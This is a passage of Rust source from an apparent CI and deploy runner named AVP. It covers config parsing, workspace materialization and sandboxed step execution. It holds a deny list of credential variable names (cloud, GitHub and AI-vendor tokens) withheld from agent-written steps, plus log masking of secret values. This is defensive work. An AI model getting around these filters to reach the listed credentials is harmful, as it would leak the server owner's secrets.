    fn try_from(f: ScheduleFields) -> std::result::Result<Self, String> {
        let hm = f.at.split_once(':').and_then(|(h, m)| Some((h.parse::<i64>().ok()?, m.parse::<i64>().ok()?))).filter(|(h, m)| (0..24).contains(h) && (0..60).contains(m) && f.at.len() == 5);
        let Some((h, m)) = hm else { return Err(format!("a schedule's at = {:?} is a time of the day in UTC, \"HH:MM\" (\"02:00\")", f.at)) };
        Ok(Schedule { at: f.at, minute: h * 60 + m, shards: f.shards })
    }
}

#[derive(Clone, Debug, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ConfiguredStep {
    pub name: String,
    pub run: String,
    /// Skip the step when the task touched no file of the kind it names ({files}: code).
    #[serde(default)]
    pub needs_files: bool,
    /// About this many related test files per job: a task whose tests reach further runs the step
    /// as several jobs side by side, each with `{shard}` as `i/n` (vitest and jest take
    /// `--shard={shard}`). AVP counts the tests through the imports to choose n; the test runner
    /// still decides which tests are related, so a proof runs the same tests, sooner.
    #[serde(default)]
    pub split: Option<usize>,
    /// Always this many jobs side by side, each with `{shard}` as `i/n`, whatever the task touched:
    /// for a suite whose runner cuts itself (nextest's `--partition count:{shard}`, Playwright's and
    /// jest's `--shard={shard}`) or a script that reads its share. Each job takes a worker.
    #[serde(default)]
    pub parts: Option<usize>,
    /// Runs as its own job, beside the job of the other steps instead of after them: a long
    /// typecheck stops waiting for a scan. It costs a machine more for the proof's length.
    #[serde(default)]
    pub own_job: bool,
    /// Secrets this step gets beside `[check] secrets`: no other step sees them.
    #[serde(default)]
    pub secrets: Vec<String>,
    /// Paths in the step's folder (a folder: what is under it) packed after it, green or red, and
    /// kept with the proof for 14 days: a coverage report, Playwright's traces, screenshots.
    #[serde(default)]
    pub artifacts: Vec<String>,
    /// `"audit"` or `"on"`: the verdict registry decides which of its tests run (`{stale_tests}`).
    /// `"impact"`: it names the tests the change reaches, beside the ones the step finds itself.
    #[serde(default)]
    pub registry: RegistryMode,
}

/// What one part spent before its first step, as `check_steps` measured it on this thread: the
/// worker sends it with its steps, the server notes it for the proof (see `note_part`).
#[derive(Clone, Copy, Debug, Default, serde::Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct Prep {
    /// Waiting for a slot on this machine.
    pub slot_s: f64,
    /// From the slot to the first step: config, setup, the tree laid out, its links.
    pub prep_s: f64,
    pub setup_s: f64,
    pub setup_ran: bool,
}

thread_local! {
    static PREP: std::cell::Cell<Prep> = std::cell::Cell::new(Prep::default());
}

/// The preparation of the last part this thread ran, and forgets it.
pub fn take_prep() -> Prep {
    PREP.with(|p| p.replace(Prep::default()))
}

/// The timing of the proofs being made, by (task or shard, tree): each part adds its own.
static TIMINGS: Mutex<Vec<((String, String), ProofTiming)>> = Mutex::new(Vec::new());

/// One part of the proof of `name` on `tree_hash` waited `wait_s` for a machine and prepared as
/// `prep` says: the proof keeps its slowest part's figures.
pub fn note_part(name: &str, tree_hash: &str, wait_s: f64, prep: &Prep) {
    let mut all = TIMINGS.lock().unwrap_or_else(|e| e.into_inner());
    let key = (name.to_string(), tree_hash.to_string());
    let i = match all.iter().position(|(k, _)| *k == key) {
        Some(i) => i,
        None => {
            all.push((key, ProofTiming::default()));
            all.len() - 1
        }
    };
    let t = &mut all[i].1;
    t.wait_s = t.wait_s.max(wait_s + prep.slot_s);
    t.prep_s = t.prep_s.max(prep.prep_s);
    t.setup_s = t.setup_s.max(prep.setup_s);
    t.setup_ran |= prep.setup_ran;
}

/// What the parts of this proof noted, forgotten here: the proof keeps it.
pub fn take_timing(name: &str, tree_hash: &str) -> Option<ProofTiming> {
    let mut all = TIMINGS.lock().unwrap_or_else(|e| e.into_inner());
    let i = all.iter().position(|((n, t), _)| n == name && t == tree_hash)?;
    Some(all.remove(i).1)
}

/// What to show of a red step: a split step lists its shares failures first, so the first share,
/// not the tail of the whole, which would be a green share's.
/// `text` without its terminal escapes (colors, cursor moves): what an agent reads of a log, where
/// each one costs tokens and says nothing. The stored log keeps them.
pub fn strip_ansi(text: &str) -> std::borrow::Cow<'_, str> {
    static ESC: std::sync::LazyLock<Regex> = std::sync::LazyLock::new(|| Regex::new(r"\x1b(?:\[[0-9;?]*[ -/]*[@-~]|\][^\x07\x1b]*(?:\x07|\x1b\\)|[@-_])").unwrap());
    ESC.replace_all(text, "")
}

pub fn red_part(output: &str) -> &str {
    output.split("\n== share ").nth(1).unwrap_or(output)
}

/// One part of a task's proof, run as its own job beside the others: the steps no step splits,
/// or one share of a step that does. Or one shard of the whole suite: its matrix's values and the
/// services it needs.
#[derive(Clone, Debug, Default, serde::Serialize, Deserialize)]
pub struct Part {
    /// Steps another part runs.
    #[serde(default)]
    pub skip: Vec<String>,
    /// The one step this part runs, its `{shard}` being `shard`.
    #[serde(default)]
    pub step: Option<String>,
    #[serde(default)]
    pub shard: Option<String>,
    /// Given to the steps beside what they see: a shard's `MATRIX_<KEY>`.
    #[serde(default)]
    pub env: Vec<(String, String)>,
    /// The services started, by name. None: every one.
    #[serde(default)]
    pub services: Option<Vec<String>>,
    /// The secrets a shard names beside `[check] secrets`: their names, the values never.
    #[serde(default)]
    pub secrets: Vec<String>,
    /// A task that changes avp.toml: the secrets the line's checks give, the most its steps get. A
    /// step that names another runs without it, as it would under the line's avp.toml.
    #[serde(default)]
    pub line_secrets: Option<Vec<String>>,
    /// What a shard keeps of what it makes (its `artifacts`). A worker from before ignores it.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub artifacts: Vec<String>,
    /// The test files `[check] auto_skip` leaves out of this proof: `{skip_files}`. A worker from
    /// before ignores it, and runs them.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub skip_files: Vec<String>,
    /// Test files a red full suite named lately, in the packages the task touches: run as if the
    /// task touched them, for a test the related ones never reach (one that reads every file of
    /// its package) goes red in the proof, before the landing. A worker from before ignores it.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub also_files: Vec<String>,
    /// By step (`full` for a shard's command): the tests `{stale_tests}` names, the registry's
    /// stale ones; empty, the step does not run. A step not here gets nothing: every test runs.
    #[serde(default, skip_serializing_if = "BTreeMap::is_empty")]
    pub stale: BTreeMap<String, Vec<String>>,
}

impl Part {
    /// The part that runs a shard of the whole suite.
    pub fn of_shard(s: &Shard) -> Part {
        Part { env: s.env.clone(), services: s.services.clone(), secrets: s.secrets.clone(), artifacts: s.artifacts.clone(), ..Default::default() }
    }
}

#[derive(Clone, Debug, Deserialize, Default)]
#[serde(deny_unknown_fields)]
pub struct AvpConfig {
    #[serde(default)]
    pub check: CheckConfig,
    /// The repo's environments: who promotes to each, and the deploy that carries it out.
    #[serde(default)]
    pub envs: std::collections::BTreeMap<String, EnvConfig>,
    #[serde(default)]
    pub line: LineConfig,
    /// What `avp stats` needs beside the records: the price of the machines.
    #[serde(default)]
    pub stats: StatsConfig,
    /// Where AVP tells people what needs them.
    #[serde(default)]
    pub notify: NotifyConfig,
    /// The repo on GitHub that AVP's bridge dispatches deploys on and writes `avp/full` to.
    #[serde(default)]
    pub github: GitHubConfig,
    /// What `avp serve` takes in from Git while a team moves over.
    #[serde(default)]
    pub git: GitConfig,
    /// What must stay fast once it was made fast: `budget.exceeded` when a day's median grows past it.
    #[serde(default)]
    pub budget: BudgetConfig,
}

/// `[budget]` in avp.toml, each a median over a day that the server checks (src/cloud/budget.rs):
/// `proof_s` (a task's proof, end to end), `full_s` (a landing to its full suite's verdict),
/// `to_<env>_s` (a landing to its environment serving it: `to_staging_s`), and
/// `machine_min_per_landing` (the proofs' and full suites' machine minutes over the landings).
#[derive(Clone, Debug, Default, Deserialize)]
#[serde(try_from = "BTreeMap<String, f64>")]
pub struct BudgetConfig(pub BTreeMap<String, f64>);

impl TryFrom<BTreeMap<String, f64>> for BudgetConfig {
    type Error = String;
    fn try_from(all: BTreeMap<String, f64>) -> Result<Self, String> {
        for (name, limit) in &all {
            let env = name.strip_prefix("to_").and_then(|n| n.strip_suffix("_s")).is_some_and(|e| !e.is_empty());
            if !(env || ["proof_s", "full_s", "machine_min_per_landing"].contains(&name.as_str())) {
                return Err(format!("[budget] {name}: the budgets are proof_s, full_s, to_<env>_s (to_staging_s) and machine_min_per_landing"));
            }
            if !(limit.is_finite() && *limit > 0.0) {
                return Err(format!("[budget] {name} = {limit}: a budget is more than 0"));
            }
        }
        Ok(Self(all))
    }
}

/// `[github]` in avp.toml, read by the bridge inside `avp serve` (AVP_GITHUB_BRIDGE=1).
#[derive(Clone, Debug, Deserialize, Default)]
pub struct GitHubConfig {
    /// `owner/name`. None: the bridge leaves this repo's GitHub alone.
    #[serde(default)]
    pub repo: Option<String>,
    /// The branch deploy workflows are dispatched on: the one the mirror writes. `main` by default.
    #[serde(default)]
    pub branch: Option<String>,
}

/// `[git]` in avp.toml: the commits that still reach a branch by Git, and the pull requests that
/// keep coming, brought into the line by the server itself.
#[derive(Clone, Debug, Deserialize, Default)]
pub struct GitConfig {
    /// The Git repo the server fetches from: a URL (on GitHub, the one whose pull requests it reads).
    #[serde(default)]
    pub remote: Option<String>,
    /// A branch whose new commits each become a task, replayed on the head, proven and landed.
    #[serde(default)]
    pub follow: Option<String>,
    /// Open pull requests become tasks: `true`, or `"land"` to land those whose proof is green.
    #[serde(default)]
    pub pull_requests: PullRequests,
    /// Seconds between two looks (default 60).
    #[serde(default)]
    pub every: Option<u64>,
}

/// `pull_requests` in `[git]`.
#[derive(Clone, Copy, Debug, Default, PartialEq, Deserialize)]
#[serde(try_from = "PullRequestsField")]
pub enum PullRequests {
    #[default]
    Off,
    /// Each one a task, left open for a person or an agent to land.
    Tasks,
    /// Each one a task, landed when its proof is green.
    Land,
}

#[derive(Deserialize)]
#[serde(untagged)]
enum PullRequestsField {
    On(bool),
    Mode(String),
}

impl TryFrom<PullRequestsField> for PullRequests {
    type Error = String;
    fn try_from(f: PullRequestsField) -> std::result::Result<Self, String> {
        match f {
            PullRequestsField::On(false) => Ok(PullRequests::Off),
            PullRequestsField::On(true) => Ok(PullRequests::Tasks),
            PullRequestsField::Mode(m) if m == "land" => Ok(PullRequests::Land),
            PullRequestsField::Mode(m) => Err(format!("pull_requests is true, false or \"land\", not {m:?}")),
        }
    }
}

/// `[notify]` in avp.toml.
#[derive(Clone, Debug, Deserialize, Default)]
pub struct NotifyConfig {
    /// The URLs AVP posts a short JSON to (Slack's `text` among its fields) when the full suite is
    /// red, a position is reverted, a task waits for a person's approval, a deploy is done or failed.
    /// `$AVP_NOTIFY_<NAME>` stands for a variable of the server's environment that holds the URL:
    /// a URL that carries a token stays out of the tree, its mirror and AVP Live.
    #[serde(default)]
    pub webhooks: Vec<String>,
}

/// `[stats]` in avp.toml.
#[derive(Clone, Debug, Default, Deserialize)]
pub struct StatsConfig {
    /// What one hour of a proof machine costs, in dollars (a 4-vCPU spot machine: about 0.10).
    /// With it, `avp stats` says what the machine time cost, in all and per landing.
    #[serde(default)]
    pub machine_hour_usd: Option<f64>,
}

/// `[line]` in avp.toml: what AVP does to the line by itself.
#[derive(Clone, Debug, Deserialize)]
pub struct LineConfig {
    /// A full suite red twice after a landing: the position that broke it is reverted, by a task
    /// AVP opens, proves and lands itself. On unless set to false.
    #[serde(default = "yes")]
    pub auto_revert: bool,
}

impl Default for LineConfig {
    fn default() -> Self {
        Self { auto_revert: true }
    }
}

fn yes() -> bool {
    true
}

/// `[envs.<name>]` in avp.toml.
#[derive(Clone, Debug, Deserialize, Default)]
pub struct EnvConfig {
    /// `full`: AVP promotes here, by itself, each position whose full suite is green.
    #[serde(default)]
    pub follow: Option<String>,
    /// Only what that environment serves can be promoted here (production after staging).
    #[serde(default)]
    pub after: Option<String>,
    /// The people who may promote here and roll back; their promotion is the approval. Empty:
    /// anyone, or on a server with accounts, the repo's admins. `promoters` says the same.
    #[serde(default, alias = "promoters")]
    pub approvers: Vec<String>,
    /// How a promotion is carried out. None: the environment moves at once.
    #[serde(default)]
    pub deploy: Option<Deploy>,
    /// A URL that answers the git commit the environment serves (`{"sha": "..."}`, or the sha
    /// alone): read by the bridge, it moves the environment, whoever deployed. With a GitHub deploy,
    /// the environment moves once it answers the promoted commit, not once the run is green.
    #[serde(default)]
    pub serves: Option<String>,
}

/// `[envs.<name>.deploy]`: a command AVP runs itself, or a GitHub workflow its bridge dispatches.
#[derive(Clone, Debug, Deserialize)]
#[serde(try_from = "DeployFields")]
pub enum Deploy {
    /// `run = "<command>"`: run on the server, in the promoted position laid out, as a proof's
    /// steps are, with `{position}` and `{git}` filled in.
    Run(String),
    /// `github_workflow = "<file>"`, its `inputs` and `approve_environment`.
    GitHub(crate::model::DeployConfig),
}

impl Deploy {
    /// What AVP's bridge carries out: the GitHub kind. AVP runs the other itself.
    pub fn github(&self) -> Option<&crate::model::DeployConfig> {
        match self {
            Deploy::GitHub(d) => Some(d),
            Deploy::Run(_) => None,
        }
    }
}

/// Every field a deploy may hold, of either kind (DeployConfig's for GitHub): one of the two, said
/// plainly when it is neither or both, where an untagged enum would only say "no variant matched".
#[derive(Deserialize)]
struct DeployFields {
    run: Option<String>,
    github_workflow: Option<String>,
    #[serde(default)]
    inputs: BTreeMap<String, String>,
    approve_environment: Option<String>,
}

impl TryFrom<DeployFields> for Deploy {
    type Error = String;
    fn try_from(f: DeployFields) -> std::result::Result<Self, String> {
        match (f.run, f.github_workflow) {
            (Some(run), None) => Ok(Deploy::Run(run)),
            (None, Some(github_workflow)) => Ok(Deploy::GitHub(crate::model::DeployConfig { github_workflow, inputs: f.inputs, approve_environment: f.approve_environment })),
            (Some(_), Some(_)) => Err("a deploy is `run` (a command AVP runs) or `github_workflow` (a workflow AVP's bridge dispatches), not both".into()),
            (None, None) => Err("a deploy needs `run` (a command AVP runs) or `github_workflow` (a workflow AVP's bridge dispatches)".into()),
        }
    }
}

pub fn read_config(tree: &Tree, objects: &Objects) -> Result<AvpConfig> {
    // trame.toml: the file's name before AVP was AVP, still read when avp.toml is absent.
    let Some((name, entry)) = ["avp.toml", "trame.toml"].into_iter().find_map(|n| tree.get(n).map(|e| (n, e))) else { return Ok(AvpConfig::default()) };
    let text = String::from_utf8(objects.get(&entry.blob)?)?;
    let cfg: AvpConfig = toml::from_str(&text).context(name)?;
    cfg.check.validate().context(name)?;
    Ok(cfg)
}

/// A file as it was laid: its blob, and what it looked like on disk right after.
#[derive(serde::Serialize, Deserialize, PartialEq)]
struct Laid {
    blob: Hash,
    mode: u32,
    stamp: Stamp,
}

fn stamp(path: &Path) -> Option<Stamp> {
    fs::symlink_metadata(path).ok().filter(crate::view::carried).map(|m| crate::view::stamp_of(&m))
}

/// Lays `tree` out in `dir` as a fresh checkout would hold it, reusing what is already there: a
/// file is written again only if its blob differs or a step changed it since, and whatever is not
/// in the tree goes (an earlier proof's outputs, a file the tree no longer has). The setup's links,
/// named in `keep`, stay. What AVP records of the folder lies beside it, never in it.
pub fn materialize(objects: &Objects, tree: &Tree, dir: &Path, keep: &[String]) -> Result<()> {
    if let Some(bad) = tree.keys().find(|p| !safe_path(p)) {
        anyhow::bail!("a path outside the candidate: {bad:?}");
    }
    if let Some(bad) = crate::view::through_link(tree) {
        anyhow::bail!("a path that goes through a symbolic link: {bad:?}");
    }
    fs::create_dir_all(dir)?;
    let marker = beside(dir, "laid");
    let previous: BTreeMap<String, Laid> = fs::read(&marker).ok().and_then(|b| serde_json::from_slice(&b).ok()).unwrap_or_default();
    let mut dirs = std::collections::HashSet::new();
    for p in tree.keys() {
        let mut s = p.as_str();
        while let Some((parent, _)) = s.rsplit_once('/') {
            if !dirs.insert(parent) {
                break;
            }
            s = parent;
        }
    }
    sweep(dir, "", tree, &dirs, keep)?;
    let mut laid = BTreeMap::new();
    for (path, entry) in tree {
        let dest = dir.join(path);
        let unchanged = previous.get(path).is_some_and(|l| l.blob == entry.blob && l.mode == entry.mode && stamp(&dest) == Some(l.stamp));
        if !unchanged {
            objects.copy_to(&entry.blob, &dest, entry.mode)?;
            // A copy keeps its object's date on macOS: older than the build an earlier candidate
            // left in `keep` (`target/`), so cargo would take the file for the one it built and the
            // proof would run what that candidate built (the full suite of position 61 ran 60's avp).
            crate::view::date_now(&dest)?;
        }
        let stamp = stamp(&dest).with_context(|| format!("{path} was not laid out"))?;
        laid.insert(path.clone(), Laid { blob: entry.blob.clone(), mode: entry.mode, stamp });
    }
    fs::write(&marker, serde_json::to_vec(&laid)?)?;
    Ok(())
}

/// A file AVP keeps about the folder `dir`, beside it: a step finds in its folder the candidate's
/// files and nothing of AVP's, as on a fresh checkout. A project's test that listed the files of its
/// checkout went red on `.avp-laid` and `.avp-linked` when they lay at the top.
pub fn beside(dir: &Path, what: &str) -> PathBuf {
    let mut name = dir.as_os_str().to_owned();
    name.push(format!(".{what}"));
    PathBuf::from(name)
}

/// Removes from `dir`/`rel` what is neither in `tree` nor a folder on the way to it, but `keep`.
fn sweep(dir: &Path, rel: &str, tree: &Tree, dirs: &std::collections::HashSet<&str>, keep: &[String]) -> Result<()> {
    // A folder of the tree a step left read-only (a test stopped before it gave the mode back) is
    // writable again, as on a fresh checkout: else nothing in it could be removed or laid again, and
    // the next step to write there would fail in this slot only.
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        if fs::metadata(dir.join(rel))?.permissions().mode() & 0o700 != 0o700 {
            fs::set_permissions(dir.join(rel), fs::Permissions::from_mode(0o755))?;
        }
    }
    for entry in fs::read_dir(dir.join(rel))? {
        let entry = entry?;
        let name = entry.file_name().to_string_lossy().to_string();
        let path = if rel.is_empty() { name.clone() } else { format!("{rel}/{name}") };
        if keep.iter().any(|k| *k == name || *k == path) {
            continue;
        }
        let is_dir = entry.file_type()?.is_dir();
        if is_dir && dirs.contains(path.as_str()) {
            sweep(dir, &path, tree, dirs, keep)?;
        } else if is_dir {
            remove_all(&entry.path())?;
        } else if !tree.contains_key(&path) {
            fs::remove_file(entry.path())?;
        }
    }
    Ok(())
}

/// `remove_dir_all`, even when a step left folders it cannot be removed from (mode 0555).
fn remove_all(path: &Path) -> Result<()> {
    if fs::remove_dir_all(path).is_ok() {
        return Ok(());
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mut stack = vec![path.to_path_buf()];
        while let Some(d) = stack.pop() {
            let _ = fs::set_permissions(&d, fs::Permissions::from_mode(0o755));
            for e in fs::read_dir(&d).into_iter().flatten().flatten() {
                if e.file_type().is_ok_and(|t| t.is_dir()) {
                    stack.push(e.path());
                }
            }
        }
    }
    fs::remove_dir_all(path).with_context(|| format!("remove {}", path.display()))
}

/// What the setup's products are made of: every file it is laid out with, and its command. A task
/// that keeps the lockfile but changes the command (or a package.json the keys do not name) makes
/// a setup of its own, never one a task with the same keys would take for its own.
fn fingerprint(subset: &Tree, setup: &str) -> String {
    let mut h = blake3::Hasher::new();
    h.update(setup.as_bytes());
    for (path, e) in subset {
        h.update(b"\0");
        h.update(path.as_bytes());
        h.update(b"\0");
        h.update(e.blob.as_bytes());
        h.update(&e.mode.to_le_bytes());
    }
    h.finalize().to_hex().to_string()
}

/// What a build needs of the environment AVP runs in, beside `LC_*`. The npm and corepack ones are
/// those the server and worker images set (deploy/).
const STEP_ENV: [&str; 15] = ["PATH", "HOME", "LANG", "TERM", "TMPDIR", "USER", "SHELL", "CARGO_HOME", "RUSTUP_HOME", "CARGO_TARGET_DIR", "XDG_CACHE_HOME", "COREPACK_HOME", "npm_config_store_dir", "pnpm_config_store_dir", "pnpm_config_package_import_method"];

/// AVP's own secret (TRAME_TOKEN is its former name): no command AVP runs gets it, a deploy neither.
fn avp_secret(name: &str) -> bool {
    matches!(name.to_ascii_uppercase().as_str(), "AVP_TOKEN" | "TRAME_TOKEN")
}

/// Never given to a step, even when AVP_PROOF_ENV names it: AVP's own secret, a cloud's credentials,
/// the forge's and the models' tokens.
fn secret(name: &str) -> bool {
    let name = name.to_ascii_uppercase();
    avp_secret(&name) || matches!(name.as_str(), "GH_TOKEN" | "GITHUB_TOKEN") || ["AWS_", "CLAUDE_", "ANTHROPIC_", "OPENAI_"].iter().any(|p| name.starts_with(p))
}

/// The names of a comma separated list (AVP_PROOF_ENV, AVP_DEPLOY_ENV).
fn names_in(list: &str) -> Vec<&str> {
    list.split(',').map(str::trim).filter(|n| !n.is_empty()).collect()
}

/// The variables of `vars` a step sees: `STEP_ENV`, `LC_*` and the names `listed` gives
/// (AVP_PROOF_ENV, comma separated), never a secret, nor a name `deploy` gives (AVP_DEPLOY_ENV): a
/// deploy's credential still listed in both, from before AVP_DEPLOY_ENV, is the deploy's alone. A
/// step runs what an agent wrote, so it gets no token of the machine, and none of the server's own
/// settings either: on 26/10 the line that develops AVP ran its server with AVP_CHECK_SLOTS=1, every
/// step inherited it, and AVP's unit tests, which start engines in the test process, shared one
/// proof slot and went red on timings.
fn step_env(vars: impl Iterator<Item = (OsString, OsString)>, listed: &str, deploy: &str) -> Vec<(OsString, OsString)> {
    let (listed, deploy) = (names_in(listed), names_in(deploy));
    vars.filter(|(k, _)| k.to_str().is_some_and(|k| (STEP_ENV.contains(&k) || k.starts_with("LC_") || (listed.contains(&k) && !deploy.contains(&k))) && !secret(k)))
        .collect()
}

/// What a step in a sandbox gets of the worker's environment: the names `listed` gives, never a
/// secret nor a deploy's, nor `STEP_ENV`: the worker's PATH, HOME or CARGO_TARGET_DIR name its own
/// folders, which the container does not have. The image says those, the sandbox the rest.
fn sandbox_env(vars: impl Iterator<Item = (OsString, OsString)>, listed: &str, deploy: &str) -> Vec<(OsString, OsString)> {
    step_env(vars, listed, deploy).into_iter().filter(|(k, _)| k.to_str().is_some_and(|k| !STEP_ENV.contains(&k) && !k.starts_with("LC_"))).collect()
}

/// What a deploy gets beside what a step sees: the variables of `vars` `listed` names
/// (AVP_DEPLOY_ENV, comma separated), a cloud's or the forge's credentials included, since listing
/// them there is how the server's owner hands a deploy what it needs. AVP's own secret, never: with
/// it, a deploy script could act on the line as anyone.
fn deploy_env(vars: impl Iterator<Item = (OsString, OsString)>, listed: &str) -> Vec<(OsString, OsString)> {
    let listed = names_in(listed);
    vars.filter(|(k, _)| k.to_str().is_some_and(|k| listed.contains(&k) && !avp_secret(k))).collect()
}

/// What an output must not show of `given`: each value, and each line of one written on several (a
/// key), when longer than 6 characters (a shorter one, a "true" or a region, would hide words that
/// say nothing), the longest first, so that a value holding another is masked whole.
fn hidden(given: &[(OsString, OsString)]) -> Vec<String> {
    let mut hidden: Vec<String> = given
        .iter()
        .map(|(_, v)| v.to_string_lossy().to_string())
        .flat_map(|v| {
            // Split as the output is told line by line: at `\n` and at `\r`.
            let lines: Vec<String> = v.split(['\n', '\r']).map(String::from).collect();
            std::iter::once(v).chain(lines)
        })
        .filter(|v| v.chars().count() > 6)
        .collect();
    hidden.sort_by_key(|v| std::cmp::Reverse(v.len()));
    hidden
}

fn mask(text: &str, hidden: &[String]) -> String {
    hidden.iter().fold(text.to_string(), |text, h| text.replace(h.as_str(), "***"))
}

/// Why `name` cannot be a secret for tests, if it cannot: not a variable's name, a name `secret`
/// refuses a step, AVP's own settings, or what AVP already gives every step.
pub fn refused_secret(name: &str) -> Option<&'static str> {
    let upper = name.to_ascii_uppercase();
    if name.is_empty() || name.len() > 128 || name.starts_with(|c: char| c.is_ascii_digit()) || !name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        Some("a secret's name is a variable's name: letters, digits and _, not starting with a digit")
    } else if secret(name) {
        Some("AVP's own token, a cloud's credentials, the forge's and the models' tokens never reach a step")
    } else if upper.starts_with("AVP_") || upper.starts_with("TRAME_") {
        Some("AVP_* and TRAME_* are AVP's own settings")
    } else if STEP_ENV.contains(&name) || upper.starts_with("LC_") || ["CI", "AVP", "TRAME", "LANG"].contains(&upper.as_str()) {
        Some("every step gets it from AVP already")
    } else {
        None
    }
}

/// A secret's name and when it was last set, in ms: all that leaves the store.
#[derive(Clone, Debug, serde::Serialize, Deserialize)]
pub struct SecretInfo {
    pub name: String,
    pub set_at: i64,
}

fn run(dir: &Path, command: &str, cancel: &AtomicBool, jail: Option<&Jail>) -> Step {
    run_with(dir, command, cancel, &[], &[], None, jail).0
}

/// `sh -c command` in `dir` as a step runs: from a scrubbed environment, `env` beside it (a shard's
/// matrix, the services' `env`), in a process group of its own. In a sandbox, the same command in
/// the job's container (`Jail::exec`): the image's environment, and only what AVP names beside it.
fn shell(dir: &Path, command: &str, env: &[(OsString, OsString)], jail: Option<&Jail>) -> Command {
    let (listed, deploy) = (std::env::var("AVP_PROOF_ENV").unwrap_or_default(), std::env::var("AVP_DEPLOY_ENV").unwrap_or_default());
    // Not the environment AVP runs in: what an agent wrote never reads the machine's secrets.
    let mut vars = match jail {
        None => step_env(std::env::vars_os(), &listed, &deploy),
        Some(_) => sandbox_env(std::env::vars_os(), &listed, &deploy),
    };
    vars.extend(env.iter().cloned());
    // The same locale as a CI runner: a test that formats money must not depend on the host. No
    // colors: an agent reads the log, and escapes are tokens that say nothing.
    vars.extend([("CI", "true"), ("AVP", "1"), ("TRAME", "1"), ("LANG", "en_US.UTF-8"), ("LC_ALL", "en_US.UTF-8"), ("NO_COLOR", "1"), ("FORCE_COLOR", "0")].map(|(k, v)| (OsString::from(k), OsString::from(v))));
    let mut cmd = match jail {
        None => {
            let mut cmd = Command::new("sh");
            cmd.arg("-c").arg(command).current_dir(dir).env_clear();
            cmd
        }
        Some(jail) => jail.exec(dir, command, &vars),
    };
    cmd.envs(vars).stdin(Stdio::null());
    // Its own process group, so that stopping it stops what it started (test runners fork).
    #[cfg(unix)]
    std::os::unix::process::CommandExt::process_group(&mut cmd, 0);
    cmd
}

/// A deploy's command, run as a proof's steps are, with the variables AVP_DEPLOY_ENV lists beside (a
/// registry's token, a cluster's config), telling `watch` each line of the output once it is
/// written: how a deploy AVP runs says where it is while it runs. Their values are masked in what
/// `watch` is told and in the output kept, which events, `avp proof` and AVP Live show.
pub fn run_deploy(dir: &Path, command: &str, watch: &mut dyn FnMut(&str)) -> Step {
    let given = deploy_env(std::env::vars_os(), &std::env::var("AVP_DEPLOY_ENV").unwrap_or_default());
    run_with(dir, command, &AtomicBool::new(false), &[], &given, Some(watch), None).0
}

/// `run`, `env` and `given` beside what a step sees, the values of `given` masked in the output and
/// in its whole log, each line dated. In a sandbox, stopped at the job's time or disk limit, and a
/// step that hit one says which.
fn run_with(dir: &Path, command: &str, cancel: &AtomicBool, env: &[(OsString, OsString)], given: &[(OsString, OsString)], mut watch: Option<&mut dyn FnMut(&str)>, jail: Option<&Jail>) -> (Step, Log) {
    let start = Instant::now();
    let mut capture = Capture::new(start);
    let hidden = hidden(given);
    let failed = |e: std::io::Error| (Step { name: String::new(), command: command.to_string(), exit: -1, seconds: 0.0, output: e.to_string() }, Log::default());
    // stdout and stderr in one file, in the order they were written: no pipe to drain while polling.
    let log = std::env::temp_dir().join(format!("avp-step-{}.log", ulid::Ulid::new()));
    let mut open = fs::OpenOptions::new();
    open.write(true).create_new(true);
    // It holds a deploy's credentials or a step's secrets as printed, before they are masked: the
    // user's alone.
    #[cfg(unix)]
    std::os::unix::fs::OpenOptionsExt::mode(&mut open, 0o600);
    let file = match open.open(&log) {
        Ok(f) => f,
        Err(e) => return failed(e),
    };
    let mut cmd = shell(dir, command, &[env, given].concat(), jail);
    match file.try_clone() {
        Ok(f) => cmd.stdout(f).stderr(file),
        Err(e) => return failed(e),
    };
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => return failed(e),
    };
    // Read back as it grows: each line dated when it comes, as a CI's log is; and told to whoever
    // watches once it ends, at `\n` or at the `\r` of a progress bar drawn again in place, and what
    // is left once the step is over.
    let mut reader = fs::File::open(&log).ok();
    let mut partial = Vec::new();
    let mut tell = |end: bool| {
        let Some(reader) = reader.as_mut() else { return };
        let mut fresh = Vec::new();
        let _ = std::io::Read::read_to_end(reader, &mut fresh);
        capture.feed(&fresh, end, &hidden);
        let Some(watch) = watch.as_mut() else { return };
        partial.extend_from_slice(&fresh);
        let mut lines: Vec<&[u8]> = partial.split(|b| *b == b'\n' || *b == b'\r').collect();
        let rest = if end { vec![] } else { lines.pop().unwrap_or_default().to_vec() };
        for line in lines {
            watch(&mask(&String::from_utf8_lossy(line), &hidden));
        }
        partial = rest;
    };
    let mut measured = Instant::now();
    let mut over = None;
    let exit = loop {
        tell(false);
        match child.try_wait() {
            Ok(Some(status)) => break status.code().unwrap_or(-1),
            Ok(None) => {}
            Err(_) => break -1,
        }
        over = jail.and_then(|j| j.over(&mut measured));
        if cancel.load(Ordering::Relaxed) || over.is_some() {
            // What runs in a container is not the client's child: the container goes with it.
            if let Some(j) = jail {
                j.kill();
            }
            // The whole group, what the step started with it, by kill(2) itself: procps 4.0.2 (Debian
            // bookworm, the server's and the workers' image) reads `kill -KILL -<group>` as every
            // process of the user, and stopping a superseded proof killed the server or the worker
            // running it (25/10, found by CI on the builder).
            #[cfg(unix)]
            unsafe {
                libc::kill(-(child.id() as i32), libc::SIGKILL);
            }
            let _ = child.kill();
            let _ = child.wait();
            break if over.is_some() { 1 } else { CANCELLED };
        }
        std::thread::sleep(Duration::from_millis(50));
    };
    tell(true);
    // Masked before it is cut, which could leave half a value on either side of the cut.
    let mut text = mask(&fs::read(&log).map(|b| String::from_utf8_lossy(&b).to_string()).unwrap_or_default(), &hidden);
    let _ = fs::remove_file(&log);
    if exit == CANCELLED {
        text.push_str("\ncancelled: the task's files changed, a newer tree is being proven");
    }
    // A limit says itself: a step killed for its memory reads as a crash otherwise.
    let hit = over.or_else(|| jail.filter(|_| exit != 0 && exit != CANCELLED).and_then(|j| limit_hit(exit, &text, &j.limits)));
    if let Some(hit) = &hit {
        text.push_str(&format!("\nsandbox: {hit}"));
    }
    if text.len() > 60_000 {
        let (mut a, mut b) = (20_000, text.len() - 40_000);
